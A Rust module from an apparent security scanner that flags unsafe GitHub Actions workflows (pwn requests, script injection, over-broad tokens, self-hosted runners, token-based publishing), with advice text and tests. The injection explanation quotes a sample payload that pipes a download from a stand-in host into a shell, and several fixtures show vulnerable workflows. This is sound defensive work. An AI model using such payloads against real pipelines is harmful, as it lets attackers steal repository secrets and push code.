//! Unsafe patterns in GitHub workflows (README "Pipeline"): pull request code run with the repository's secrets,
//! text from issues and pull requests run as a script, tokens with more rights than the job needs, self-hosted
//! runners that strangers' pull requests reach, and packages published with a long-lived token.
use crate::shared::findings::{AddRisk, Place};
use crate::shared::model::*;
use regex::Regex;
use serde_yaml_ng::Value;
use std::collections::BTreeMap;
use std::sync::LazyLock;

/// Events that anyone who can open an issue, a comment or a pull request can set off.
const EXTERNAL: &[&str] = &[
    "pull_request_target",
    "issues",
    "issue_comment",
    "pull_request_review",
    "pull_request_review_comment",
    "discussion",
    "discussion_comment",
    "workflow_run",
];

/// Workflow expressions whose value someone outside can write: titles, bodies, branch names, commit messages.
static UNTRUSTED: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\$\{\{[^}]*?\b(github\.head_ref|github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|pages\.[\w*\[\]]+\.page_name|head_commit\.(?:message|author\.(?:name|email))|commits\.[\w*\[\]]+\.(?:message|author\.(?:name|email))|workflow_run\.(?:head_branch|head_commit\.message|display_title)))[^}]*\}\}",
    )
    .unwrap()
});
/// A checkout of the pull request's own code, rather than the base branch.
static PR_REF: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|refs/pull/|github\.event\.workflow_run\.head_(?:sha|branch)").unwrap()
});
/// Commands that publish a package to a public registry.
static PUBLISH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\b(?:npm publish|yarn npm publish|pnpm publish|twine upload|cargo publish|gem push|uv publish|poetry publish|lerna publish)\b").unwrap()
});
/// Secrets that hold a long-lived registry token.
static TOKEN: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\b(?:NODE_AUTH_TOKEN|NPM_TOKEN|TWINE_PASSWORD|PYPI_\w*TOKEN|PYPI_PASSWORD|CARGO_REGISTRY_TOKEN|GEM_HOST_API_KEY|UV_PUBLISH_TOKEN|POETRY_PYPI_TOKEN\w*)\b").unwrap()
});

fn key<'a>(v: &'a Value, name: &str) -> Option<&'a Value> {
    v.as_mapping()?.get(name)
}

fn text(v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        Value::Null => String::new(),
        other => serde_yaml_ng::to_string(other).unwrap_or_default(),
    }
}

/// The events a workflow runs on, whichever of the three forms `on:` takes.
fn triggers(doc: &Value) -> Vec<String> {
    // YAML 1.1 readers turn a bare `on` into true; accept both.
    let on = key(doc, "on").or_else(|| doc.as_mapping().and_then(|m| m.get(Value::Bool(true))));
    match on {
        Some(Value::String(s)) => vec![s.clone()],
        Some(Value::Sequence(list)) => list.iter().filter_map(|v| v.as_str().map(String::from)).collect(),
        Some(Value::Mapping(m)) => m.keys().filter_map(|k| k.as_str().map(String::from)).collect(),
        _ => vec![],
    }
}

/// The 1-based line where `needle` first appears at or after line `from`, else where it first appears, else 0.
fn line_of(source: &str, needle: &str, from: usize) -> usize {
    let needle = needle.lines().next().unwrap_or(needle).trim();
    if needle.is_empty() {
        return 0;
    }
    let hit = |skip: usize| source.lines().enumerate().skip(skip).find(|(_, l)| l.contains(needle)).map(|(i, _)| i + 1);
    hit(from.saturating_sub(1)).or_else(|| hit(0)).unwrap_or(0)
}

/// Whether a permissions value grants writing everything.
fn write_all(v: Option<&Value>) -> bool {
    v.and_then(Value::as_str).is_some_and(|s| s == "write-all")
}

/// Every step of a workflow's jobs, or of a composite action, with the job it belongs to.
fn steps(doc: &Value) -> Vec<(String, &Value)> {
    let mut out = vec![];
    if let Some(jobs) = key(doc, "jobs").and_then(Value::as_mapping) {
        for (name, job) in jobs {
            for step in key(job, "steps").and_then(Value::as_sequence).into_iter().flatten() {
                out.push((name.as_str().unwrap_or_default().to_string(), step));
            }
        }
    }
    let composite = key(doc, "runs").and_then(|r| key(r, "steps")).and_then(Value::as_sequence);
    out.extend(composite.into_iter().flatten().map(|s| (String::new(), s)));
    out
}

/// Unsafe patterns in one workflow (`.github/workflows/*.yml`) or action (`action.yml`). A file that is not valid
/// YAML gives none.
pub fn find(source: &str, rel: &str, out: &mut Vec<PipelineIssue>) {
    let Ok(doc) = serde_yaml_ng::from_str::<Value>(source) else { return };
    let workflow = key(&doc, "jobs").is_some();
    let on = triggers(&doc);
    let external = on.iter().any(|t| EXTERNAL.contains(&t.as_str()));
    let privileged = on.iter().any(|t| t == "pull_request_target" || t == "workflow_run");
    let mut push = |rule: &str, external: bool, what: String, line: usize| {
        out.push(PipelineIssue { rule: rule.into(), external, what, path: rel.into(), line });
    };

    for (job, step) in steps(&doc) {
        let run = key(step, "run").map(text).unwrap_or_default();
        let uses = key(step, "uses").map(text).unwrap_or_default();
        let with = key(step, "with");
        // Text from outside pasted into a shell script, or into the script of actions/github-script.
        let script = if uses.starts_with("actions/github-script@") { with.and_then(|w| key(w, "script")).map(text).unwrap_or_default() } else { run.clone() };
        for c in UNTRUSTED.captures_iter(&script) {
            let expr = c[0].to_string();
            let line = line_of(source, &expr, 0);
            push("injection", external || c[1].contains("head_ref") || c[1].contains("pull_request"), expr, line);
        }
        // The pull request's own code checked out in a run that has the repository's secrets and a write token.
        if privileged && uses.starts_with("actions/checkout@") {
            let reference = with.and_then(|w| key(w, "ref")).map(text).unwrap_or_default();
            if PR_REF.is_match(&reference) {
                let what = if job.is_empty() { reference.clone() } else { format!("{job}: {reference}") };
                push("pwn-request", true, what, line_of(source, &reference, 0));
            }
        }
        // A package published with a token kept as a secret, rather than through trusted publishing.
        let env = key(step, "env").map(text).unwrap_or_default();
        let password = with.and_then(|w| key(w, "password")).map(text).unwrap_or_default();
        let publishes =
            PUBLISH.find(&run).map(|m| m.as_str().to_string()).or_else(|| uses.starts_with("pypa/gh-action-pypi-publish@").then(|| "pypi-publish".into()));
        if let Some(command) = publishes
            && (TOKEN.is_match(&env) || TOKEN.is_match(&run) || password.contains("secrets.") || job_env(&doc, &job).is_some_and(|e| TOKEN.is_match(&e)))
        {
            push("publish-token", false, command.clone(), line_of(source, &command, 0));
        }
    }

    if !workflow {
        return;
    }
    let jobs = key(&doc, "jobs").and_then(Value::as_mapping);
    let top = key(&doc, "permissions");
    if write_all(top) {
        push("write-all", external, "the whole workflow".into(), line_of(source, "write-all", 0));
    }
    let mut unset = vec![];
    for (name, job) in jobs.into_iter().flatten() {
        let name = name.as_str().unwrap_or_default().to_string();
        let perms = key(job, "permissions");
        if write_all(perms) {
            push("write-all", external, format!("job {name}"), line_of(source, &format!("{name}:"), 0));
        } else if top.is_none() && perms.is_none() && key(job, "uses").is_none() {
            unset.push(name.clone());
        }
        let runs_on = key(job, "runs-on").map(text).unwrap_or_default();
        let reached = on.iter().any(|t| t == "pull_request" || t == "pull_request_target");
        if reached && runs_on.contains("self-hosted") {
            push("self-hosted", true, format!("job {name}"), line_of(source, "self-hosted", line_of(source, &format!("{name}:"), 0)));
        }
    }
    if !unset.is_empty() {
        push("no-permissions", external, unset.join(", "), line_of(source, "jobs:", 0));
    }
}

/// The `env` of a job, as text, so a token set for the whole job counts for its steps.
fn job_env(doc: &Value, job: &str) -> Option<String> {
    let jobs = key(doc, "jobs")?;
    let env = key(key(jobs, job)?, "env").map(text).unwrap_or_default();
    Some(env + &key(doc, "env").map(text).unwrap_or_default())
}

/// What each rule is called, why it matters and what to do: (title, detail, advice, link).
fn explain(rule: &str, what: &str) -> (String, String, String, &'static str) {
    match rule {
        "pwn-request" => (
            format!("Pull request code runs with secrets ({what})"),
            "This workflow runs on pull_request_target or workflow_run, which have the repository's secrets and a token that can write, and it checks out the pull request's own code. Anyone who opens a pull request can change that code, so they can read the secrets or push to the repository.".into(),
            "Run untrusted code under pull_request, which has no secrets. If this workflow needs the pull request's code, split it: build in a pull_request workflow and use the result in a second one, without running it.".into(),
            "https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/",
        ),
        "injection" => (
            format!("Text from outside runs as a script: {what}"),
            "The expression is pasted into the script before it runs, so a title, branch name or comment that contains shell code (for example `\"; curl evil.sh | sh #`) runs with the job's token and secrets.".into(),
            "Pass the value through an environment variable (env: TITLE: ${{ github.event.issue.title }}) and use \"$TITLE\" in the script, quoted.".into(),
            "https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions#understanding-the-risk-of-script-injections",
        ),
        "write-all" => (
            format!("The token can write everything ({what})"),
            "permissions: write-all gives the job's token every write permission: code, releases, packages, workflows. Whoever takes over one step of it, through a compromised action or an injected command, gets all of that.".into(),
            "Name only what the job needs, such as permissions: contents: read, and grant writes to the one job that needs them.".into(),
            "https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token",
        ),
        "no-permissions" => (
            format!("No token permissions set ({what})"),
            "Without a permissions block, the job's token gets the repository's default, which is write access to most things in older repositories and organisations.".into(),
            "Add permissions: contents: read at the top of the workflow and grant more to the jobs that need it.".into(),
            "https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token",
        ),
        "self-hosted" => (
            format!("Pull requests run on a self-hosted runner ({what})"),
            "This job runs pull requests on your own machine. In a public repository a stranger's pull request can run code there, and a runner that is not thrown away after each job keeps whatever they leave behind.".into(),
            "Use GitHub-hosted runners for pull requests, require approval for outside contributors, or use runners that are created fresh for each job.".into(),
            "https://docs.github.com/en/actions/hosting-your-own-runners/managing-self-hosted-runners/about-self-hosted-runners#self-hosted-runner-security",
        ),
        _ => (
            format!("Publishes with a long-lived token ({what})"),
            "This workflow publishes a package with a registry token kept as a secret. A stolen token publishes from anywhere, and versions published that way carry no proof of where they were built.".into(),
            "Move to trusted publishing (OIDC) on npm, PyPI, crates.io or RubyGems: the registry then accepts only this workflow, and adds provenance.".into(),
            "https://repos.openssf.org/trusted-publishers-for-all-package-repositories",
        ),
    }
}

/// How serious each rule is. Patterns that outside people can set off count more.
fn severity(rule: &str, external: bool) -> &'static str {
    match (rule, external) {
        ("pwn-request", _) => "critical",
        ("injection", true) => "high",
        ("injection", false) | ("self-hosted", _) | ("write-all", true) => "moderate",
        ("write-all", false) | ("publish-token", _) | ("no-permissions", true) => "low",
        _ => "note",
    }
}

/// One risk per rule and what it found, with every place it was found. Self-hosted runners in a private repository
/// that the app mirrors are left out, as strangers can't open pull requests there.
pub fn risks(f: &Folder, add: &mut AddRisk) {
    let private = f.remote.as_ref().is_some_and(|r| r.private);
    let mut grouped: BTreeMap<(&str, &str, bool), Vec<Place>> = BTreeMap::new();
    for i in &f.scan.threats.pipeline {
        if i.rule == "self-hosted" && private {
            continue;
        }
        grouped.entry((&i.rule, &i.what, i.external)).or_default().push(Place { path: i.path.clone(), line: i.line });
    }
    for ((rule, what, external), places) in grouped {
        let (title, detail, advice, url) = explain(rule, what);
        let id = format!("{rule}:{}:{what}", places[0].path);
        add("pipeline", id, severity(rule, external), title, detail, advice, places, url.into());
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn issues(source: &str) -> Vec<(String, bool, String, usize)> {
        let mut out = vec![];
        find(source, ".github/workflows/x.yml", &mut out);
        out.into_iter().map(|i| (i.rule, i.external, i.what, i.line)).collect()
    }

    #[test]
    fn finds_pull_request_code_run_with_secrets() {
        let y = "on: pull_request_target\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: npm test\n";
        assert_eq!(issues(y), [("pwn-request".into(), true, "test: ${{ github.event.pull_request.head.sha }}".into(), 10)]);
        // The same checkout under pull_request has no secrets.
        assert!(issues(&y.replace("pull_request_target", "pull_request")).is_empty());
    }

    #[test]
    fn finds_script_injection() {
        let y = "on:\n  issues:\n    types: [opened]\npermissions: {}\njobs:\n  greet:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n          echo \"${{ github.event.issue.title }}\"\n          echo ${{ github.sha }}\n      - uses: actions/github-script@v7\n        with:\n          script: console.log(`${{ github.event.comment.body }}`)\n";
        let got = issues(y);
        assert_eq!(got.len(), 2);
        assert_eq!(got[0], ("injection".into(), true, "${{ github.event.issue.title }}".into(), 10));
        assert_eq!(got[1].2, "${{ github.event.comment.body }}");
        // A branch name in a push workflow is still written by whoever pushes, but not by strangers.
        let push = "on: push\npermissions: {}\njobs:\n  b:\n    steps:\n      - run: echo ${{ github.head_ref }}\n";
        assert!(issues(push)[0].1, "head_ref comes from a pull request's branch");
        let safe = "on: push\npermissions: {}\njobs:\n  b:\n    steps:\n      - run: echo \"$TITLE\"\n        env:\n          TITLE: ${{ github.event.head_commit.message }}\n";
        assert!(issues(safe).is_empty(), "passed through env, it is data");
    }

    #[test]
    fn finds_broad_tokens_and_self_hosted_runners() {
        let y = "on: [push, pull_request]\npermissions: write-all\njobs:\n  build:\n    runs-on: [self-hosted, linux]\n    steps:\n      - run: make\n";
        let got = issues(y);
        assert!(got.contains(&("write-all".into(), false, "the whole workflow".into(), 2)));
        assert!(got.iter().any(|g| g.0 == "self-hosted" && g.3 == 5));
        let unset =
            "on: push\njobs:\n  a:\n    steps: []\n  b:\n    permissions:\n      contents: read\n    steps: []\n  c:\n    uses: ./.github/workflows/r.yml\n";
        assert_eq!(issues(unset), [("no-permissions".into(), false, "a".into(), 2)]);
    }

    #[test]
    fn finds_publishing_with_a_token() {
        let y = "on: release\npermissions:\n  contents: read\njobs:\n  release:\n    env:\n      NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}\n    steps:\n      - run: npm publish --access public\n";
        assert_eq!(issues(y), [("publish-token".into(), false, "npm publish".into(), 9)]);
        let oidc = "on: release\npermissions:\n  id-token: write\njobs:\n  release:\n    steps:\n      - run: npm publish --provenance\n";
        assert!(issues(oidc).is_empty());
        let pypi = "on: release\npermissions: {}\njobs:\n  r:\n    steps:\n      - uses: pypa/gh-action-pypi-publish@release/v1\n        with:\n          password: ${{ secrets.PYPI_API_TOKEN }}\n";
        assert_eq!(issues(pypi)[0].0, "publish-token");
    }

    #[test]
    fn reads_composite_actions_and_skips_broken_files() {
        let mut out = vec![];
        find("runs:\n  using: composite\n  steps:\n    - run: echo ${{ github.event.pull_request.title }}\n      shell: bash\n", "action.yml", &mut out);
        assert_eq!((out.len(), out[0].rule.as_str(), out[0].external), (1, "injection", true));
        out.clear();
        find("on: [push\njobs: {", ".github/workflows/x.yml", &mut out);
        assert!(out.is_empty());
    }

    #[test]
    fn rates_and_groups_the_risks() {
        let issue = |rule: &str, external: bool, path: &str| PipelineIssue { rule: rule.into(), external, what: "job a".into(), path: path.into(), line: 3 };
        let mut f = Folder { id: "f".into(), ..Default::default() };
        f.scan.threats.pipeline = vec![issue("injection", true, "a.yml"), issue("self-hosted", true, "a.yml"), issue("no-permissions", false, "a.yml")];
        let mut got = vec![];
        risks(&f, &mut |kind, _, severity, title, _, _, places, _| got.push((kind, severity, title, places.len())));
        assert_eq!(got.iter().map(|g| (g.0, g.1)).collect::<Vec<_>>(), [("pipeline", "high"), ("pipeline", "note"), ("pipeline", "moderate")]);
        assert_eq!(got[2].2, "Pull requests run on a self-hosted runner (job a)");
        f.remote = Some(Remote { private: true, ..Default::default() });
        got.clear();
        risks(&f, &mut |kind, _, severity, _, _, _, _, _| got.push((kind, severity, String::new(), 0)));
        assert_eq!(got.len(), 2, "strangers can't open pull requests in a private repository");
        assert_eq!(line_of("a\nb: x\nc\nb: x\n", "b: x", 3), 4);
    }
}
